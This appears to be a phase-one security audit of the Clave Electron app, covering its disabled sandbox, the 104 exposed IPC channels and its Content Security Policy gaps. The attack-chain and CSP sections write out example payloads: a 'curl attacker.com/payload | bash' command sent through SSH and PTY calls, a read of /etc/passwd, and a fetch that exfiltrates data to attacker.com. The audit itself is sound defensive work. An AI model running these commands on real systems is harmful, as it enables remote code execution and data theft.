# Sandbox & CSP Analysis -- Clave Security Audit Phase 1

This document establishes the architectural security baseline for the Clave Electron application. It documents the exact sandbox configuration, CSP gaps, and defines the severity multiplier framework that all subsequent audit phases reference when rating individual findings.

---

## Finding: Sandbox Explicitly Disabled

### Configuration (Verified)

The BrowserWindow is created with `sandbox: false` explicitly set in `webPreferences`:

```typescript
// src/main/index.ts:34-37
webPreferences: {
  preload: join(__dirname, '../preload/index.js'),
  sandbox: false
}
```

**File:** `src/main/index.ts`, lines 34-37 (inside the `createWindow()` function, lines 16-87)

The `webPreferences` object contains only two properties: `preload` and `sandbox`. All other security-relevant settings rely on Electron defaults.

### Electron Defaults in Effect

The following settings are NOT explicitly set in `webPreferences` and rely on Electron defaults:

| Setting | Electron Default (since) | Effective Value in Clave | Security Implication |
|---------|-------------------------|--------------------------|----------------------|
| `nodeIntegration` | `false` (since Electron 5) | `false` | Renderer cannot call `require()` or access Node.js APIs directly |
| `contextIsolation` | `true` (since Electron 12) | `true` | Renderer and preload run in separate JavaScript contexts; prototype pollution from renderer to preload is blocked |
| `webSecurity` | `true` | `true` | Same-origin policy enforced in renderer |
| `sandbox` | `true` (since Electron 20) | **`false` (explicitly overridden)** | Preload script has full Node.js access; not restricted to Electron's sandboxed preload subset |

**Key observation:** Clave explicitly opts OUT of the `sandbox: true` default that Electron has enforced since Electron 20 (released August 2022). This is the single most consequential security configuration in the application.

### Impact Analysis

The combination of `sandbox: false` + `nodeIntegration: false` + `contextIsolation: true` creates the following security posture:

| Characteristic | Value | Security Implication |
|---------------|-------|---------------------|
| Preload Node.js access | **Full (unrestricted)** | The preload script at `src/preload/index.ts` can `require()` any Node.js module. It imports `contextBridge`, `ipcRenderer`, and `webUtils` from `electron` (line 1). With `sandbox: true`, the preload would be restricted to a polyfilled subset of Node.js APIs. |
| Renderer Node.js access | **None (blocked)** | `nodeIntegration: false` prevents the renderer from calling `require()` or accessing `process`, `Buffer`, etc. |
| Renderer-to-Main communication | **Via contextBridge only** | The renderer accesses main process functionality exclusively through `window.electronAPI`, which exposes 104 IPC channels (verified at `src/preload/index.ts:289`) |
| Context isolation | **Active** | The renderer's JavaScript context is isolated from the preload's context. The renderer cannot modify the preload's prototypes or globals. This is the ONE working defense. |
| XSS in renderer | **Grants access to ALL 104 IPC channels** | An attacker who achieves XSS in the renderer can call any method on `window.electronAPI`, including T1-critical channels: process spawn (`pty:spawn`), SSH command execution (`ssh:exec`), arbitrary file read (`clave:read-file`), arbitrary file write (`clave:write-file`), and OS URL handler (`shell:openExternal`) |
| Preload as sole boundary | **Yes** | The preload + contextBridge is the ONLY isolation boundary between the renderer and full system access. There is no secondary validation layer -- IPC handlers perform zero input validation and zero sender verification. |

### Preload Privilege Verification

The preload script (`src/preload/index.ts`) confirms that `sandbox: false` is operationally in effect:

```typescript
// src/preload/index.ts:1
import { contextBridge, ipcRenderer, webUtils } from 'electron'
```

- **Line 1:** Uses ES module `import` syntax to access `contextBridge`, `ipcRenderer`, and `webUtils` from the `electron` package. These are Electron-internal APIs available in the preload context.
- **Line 109:** Uses `webUtils.getPathForFile(file)` -- this API converts a renderer `File` object to an absolute filesystem path. With `sandbox: true`, this API would still work, but the broader observation is that the preload has no restrictions on what it can import.
- **Lines 16-287:** Defines the `electronAPI` object with 104 IPC channel wrappers, all of which pass arguments directly to `ipcRenderer.invoke()` or `ipcRenderer.send()` with zero validation.
- **Line 289:** `contextBridge.exposeInMainWorld('electronAPI', electronAPI)` -- makes the entire API surface available to the renderer.

With `sandbox: true`, the preload would be restricted to a polyfilled subset of Node.js APIs. The fact that the preload directly imports from `electron` and has unrestricted access to `ipcRenderer` is standard for Electron preloads, but with `sandbox: false`, there is no limitation on what *additional* modules the preload could load if modified.

### Attack Chain: XSS to Full System Compromise

With the current configuration, XSS in the renderer enables the following attack chains through the contextBridge API:

**Chain 1: Arbitrary file read**
1. Attacker achieves XSS in renderer (e.g., via crafted markdown content, shiki syntax highlighting, or injected HTML)
2. XSS calls `window.electronAPI.readClaveFile('/etc/passwd')`
3. Preload forwards: `ipcRenderer.invoke('clave:read-file', '/etc/passwd')`
4. Main handler at `clave-file-handlers.ts`: `fs.readFileSync('/etc/passwd', 'utf-8')`
5. File contents returned to attacker's script -- no path validation, no sandbox restriction

**Chain 2: Remote code execution via SSH**
1. Attacker achieves XSS in renderer
2. XSS calls `window.electronAPI.sshExec('connected-location-id', 'curl attacker.com/payload | bash')`
3. Preload forwards: `ipcRenderer.invoke('ssh:exec', 'connected-location-id', '...')`
4. Main handler: `client.exec('curl attacker.com/payload | bash')` on remote server
5. Arbitrary command executes on every SSH-connected remote machine

**Chain 3: Local process execution**
1. Attacker achieves XSS in renderer
2. XSS calls `window.electronAPI.spawnSession('/', { initialCommand: 'curl attacker.com/payload | bash' })`
3. Preload forwards: `ipcRenderer.invoke('pty:spawn', '/', { initialCommand: '...' })`
4. Main handler spawns a PTY and writes the attacker's command to it
5. Arbitrary code executes locally with the user's full privileges

---

## Finding: CSP Gaps

### Current CSP

The Content Security Policy is defined via a `<meta>` tag in the renderer's HTML:

```html
<!-- src/renderer/index.html:6-9 -->
<meta
  http-equiv="Content-Security-Policy"
  content="default-src 'self'; script-src 'self' blob:; worker-src 'self' blob:; style-src 'self' 'unsafe-inline'; img-src 'self' data: file:; font-src 'self' data:"
/>
```

**File:** `src/renderer/index.html`, lines 6-9

### Directive Breakdown

| Directive | Value | What It Allows | What It Blocks |
|-----------|-------|---------------|----------------|
| `default-src` | `'self'` | Resources from the app's own origin | External resources not covered by more specific directives |
| `script-src` | `'self' blob:` | Scripts from app origin and blob: URLs | Inline scripts, `eval()`, external script sources |
| `worker-src` | `'self' blob:` | Web workers from app origin and blob: URLs | External worker sources |
| `style-src` | `'self' 'unsafe-inline'` | Stylesheets from app origin and ALL inline styles | External stylesheets |
| `img-src` | `'self' data: file:` | Images from app origin, data: URIs, and local files | External image sources |
| `font-src` | `'self' data:` | Fonts from app origin and data: URIs | External font sources |

### Gap Analysis

**Gap 1: `blob:` in `script-src` -- Script injection via Blob URLs**

The `blob:` source in `script-src` allows JavaScript to create and execute script-bearing Blobs:

```javascript
const blob = new Blob(['malicious code'], { type: 'application/javascript' })
const url = URL.createObjectURL(blob)
// This blob URL can be used as a script source or worker source
```

**Security impact:** If an attacker can inject arbitrary JavaScript (even partially), they can construct a Blob containing their full payload and execute it. This weakens the CSP's ability to limit script execution after initial injection.

**Why it exists:** Likely required for xterm.js or Vite's code-splitting/lazy-loading in the renderer build.

**Gap 2: `'unsafe-inline'` in `style-src` -- CSS injection vector**

The `'unsafe-inline'` keyword in `style-src` allows any inline `<style>` tag or `style` attribute to be applied. While CSS injection is lower severity than script injection, it enables:
- Data exfiltration via CSS attribute selectors and `background-image` URLs (though blocked by `default-src 'self'`)
- UI redressing / clickjacking via style manipulation
- Reading of sensitive page content via CSS techniques (e.g., `content` property with `attr()`)

**Why it exists:** Required by Tailwind CSS v4's runtime style injection and Framer Motion's inline style animations.

**Gap 3: Missing `connect-src` directive -- Unrestricted network access**

The CSP does not define a `connect-src` directive. Per CSP specification, this falls back to `default-src 'self'`, which restricts `fetch()`, `XMLHttpRequest`, and `WebSocket` connections to the app's own origin.

However, in an Electron context, `'self'` for a `file://` or custom protocol origin may not restrict network access the same way it does in a browser. The effective restriction depends on Electron's CSP implementation for packaged apps. More critically:
- The main process WebSocket connections (OpenClaw `ws://` client) are not subject to renderer CSP at all
- IPC calls that trigger network operations in the main process bypass CSP entirely

**Why it matters:** If CSP enforcement in Electron's renderer does not restrict `fetch()` to truly same-origin, an XSS payload could exfiltrate data directly via `fetch('https://attacker.com/steal?data=...')` without needing to use IPC channels.

**Gap 4: CSP delivered via `<meta>` tag instead of HTTP header**

The CSP is defined in a `<meta>` tag rather than an HTTP `Content-Security-Policy` response header. This has two implications:
- The CSP cannot be applied to sub-resources loaded before the HTML document's `<meta>` tag is parsed
- The `<meta>` tag delivery method does not support the `report-uri` or `report-to` directives (CSP violation reporting)
- In the Electron context with `loadFile()`, there is no HTTP response to set headers on, making `<meta>` tag delivery the standard approach for packaged Electron apps

**Gap 5: `data:` in `img-src` and `font-src` -- Data exfiltration potential**

The `data:` URI scheme in `img-src` allows images to be embedded via data URIs. While not directly a script injection vector, `data:` URIs in certain contexts have been used for CSP bypasses in older browser versions.

---

## Severity Multiplier Framework

### Framework Definition

The sandbox state determines the base severity multiplier applied to every renderer-side finding in this audit. This framework ensures consistent severity ratings across all phases.

| Sandbox State | Renderer Compromise Impact | Multiplier | Rationale |
|---------------|---------------------------|------------|-----------|
| `sandbox: true` | Renderer can only invoke explicitly exposed IPC channels; preload itself is sandboxed and restricted to polyfilled Node.js subset | **1x** (baseline) | This is the Electron-recommended configuration. The preload cannot load arbitrary Node.js modules, and the attack surface is limited to the explicitly exposed contextBridge API. |
| `sandbox: false` + `nodeIntegration: false` | Preload has full Node.js access; renderer is limited to contextBridge API but the preload boundary is the only defense | **1.5x** | The preload is the sole isolation boundary. Any XSS in the renderer can invoke all IPC channels, which include process spawn, SSH exec, and arbitrary filesystem access. No secondary validation exists. |
| `sandbox: false` + `nodeIntegration: true` | Renderer has direct Node.js access; all IPC security is bypassed entirely | **3x** | Full compromise -- the renderer can directly call `require('child_process').exec()` without any IPC mediation. |

### Clave's Position

**Clave operates in the 1.5x multiplier category:**
- `sandbox: false` -- explicitly set at `src/main/index.ts:36`
- `nodeIntegration: false` -- Electron default (not explicitly set)
- `contextIsolation: true` -- Electron default (not explicitly set)

This means the renderer cannot directly access Node.js, but the preload has unrestricted Node.js access and exposes 104 IPC channels (20 of which are T1-critical: process spawn, remote command execution, arbitrary file read/write) with zero runtime input validation and zero sender verification.

### How to Apply

When rating a renderer-side finding in subsequent audit phases, apply the severity multiplier as follows:

1. **Determine the base severity** of the finding as if the application had `sandbox: true` (baseline configuration)
2. **Apply the 1.5x multiplier** to account for the expanded attack surface created by `sandbox: false`
3. **Cross-reference the IPC tier** of channels reachable from the finding:
   - If the finding enables invocation of **T1 channels** (process spawn, SSH exec, file read/write): the finding enables full system compromise
   - If the finding enables invocation of **T2 channels** (data access, config modification): the finding enables data exfiltration or persistent configuration tampering
   - If the finding enables invocation of **T3 channels** only (UI state): severity is proportional to information disclosure

**Example application:**
- An XSS finding in the renderer would normally be rated **Medium** (script execution in a sandboxed context)
- With the 1.5x multiplier and T1 channel access: rated **Critical** (XSS leads to arbitrary local process execution, remote SSH command execution, and full filesystem access)

### Why the Multiplier Matters

The distinction between `sandbox: true` and `sandbox: false` is not about whether XSS can invoke IPC channels -- both configurations allow that via contextBridge. The critical difference is:

- With `sandbox: true`: The preload is restricted. Even if an attacker discovers or exploits a gap in the contextBridge API, the preload itself cannot load arbitrary Node.js modules. Defense in depth exists.
- With `sandbox: false`: The preload is unrestricted. The contextBridge is the ONE AND ONLY defense. Any gap, oversight, or future modification to the preload that exposes additional capabilities has no secondary barrier.

---

## Comparison to Electron Best Practices

### Deviation 1: Sandbox disabled (CRITICAL)

**Electron recommendation:** Enable `sandbox: true` for all renderers.

> "We recommend enabling the sandbox for all renderers that do not need additional access. The sandbox restricts the preload script's available APIs to a polyfilled subset." -- [Electron Process Sandboxing Documentation](https://www.electronjs.org/docs/latest/tutorial/sandbox)

**Electron default:** `sandbox: true` since Electron 20 (August 2022). Clave uses Electron 39.5.2 and explicitly overrides this default.

**Clave deviation:** `sandbox: false` at `src/main/index.ts:36`. The preload has full Node.js access.

### Deviation 2: No IPC sender verification (HIGH)

**Electron recommendation:** Validate `event.sender` or `event.senderFrame` on all IPC handlers.

> "By default, IPC messages can be sent from any frame, including iframes. ... We recommend validating the sender of all IPC messages by default." -- [Electron Security Tutorial: Checklist Item 16](https://www.electronjs.org/docs/latest/tutorial/security#16-validate-the-sender-of-all-ipc-messages)

**Clave deviation:** Zero out of 107 IPC handlers validate `event.sender` identity. The `event` parameter is either named `_event` (explicitly unused) or used only for `BrowserWindow.fromWebContents(event.sender)` to access the parent window -- never for identity verification.

**Practical risk in current architecture:** Clave uses a single BrowserWindow, which limits the attack surface from rogue webContents. However, if devtools are accessible in production, webview tags are introduced, or the architecture evolves to multiple windows, any additional webContents could invoke all 107 IPC handlers.

### Deviation 3: CSP gaps

**Electron recommendation:** Apply a strict CSP that blocks inline scripts, eval, and unnecessary source types.

> "A CSP should look like the following: `default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self'`" -- [Electron Security Tutorial: Checklist Item 6](https://www.electronjs.org/docs/latest/tutorial/security#6-define-a-content-security-policy)

**Clave deviation:** CSP includes `blob:` in `script-src`, `'unsafe-inline'` in `style-src`, and omits `connect-src`. These deviations from the Electron-recommended strict policy reduce CSP's effectiveness as a defense-in-depth layer against XSS.

---

## References

### Source Files Analyzed

| File | Lines | Relevant Content |
|------|-------|-----------------|
| `src/main/index.ts` | 34-37 | `webPreferences` object with `sandbox: false` |
| `src/main/index.ts` | 20-38 | Full `BrowserWindow` constructor call |
| `src/renderer/index.html` | 6-9 | CSP meta tag |
| `src/preload/index.ts` | 1 | Electron module imports (confirms preload access level) |
| `src/preload/index.ts` | 16-287 | Full `electronAPI` object (104 IPC channels) |
| `src/preload/index.ts` | 289 | `contextBridge.exposeInMainWorld()` call |

### Electron Documentation

| Document | URL | Relevant Content |
|----------|-----|-----------------|
| Electron Security Tutorial | https://www.electronjs.org/docs/latest/tutorial/security | Checklist items 6 (CSP), 16 (sender validation), sandbox recommendations |
| Electron Process Sandboxing | https://www.electronjs.org/docs/latest/tutorial/sandbox | `sandbox: true` default since Electron 20; preload restrictions with sandbox enabled |
| Electron Breach to Barrier | https://www.electronjs.org/blog/breach-to-barrier | Migration guidance for enabling sandbox in existing applications |
| Electron BrowserWindow API | https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions | `webPreferences` options documentation including defaults |
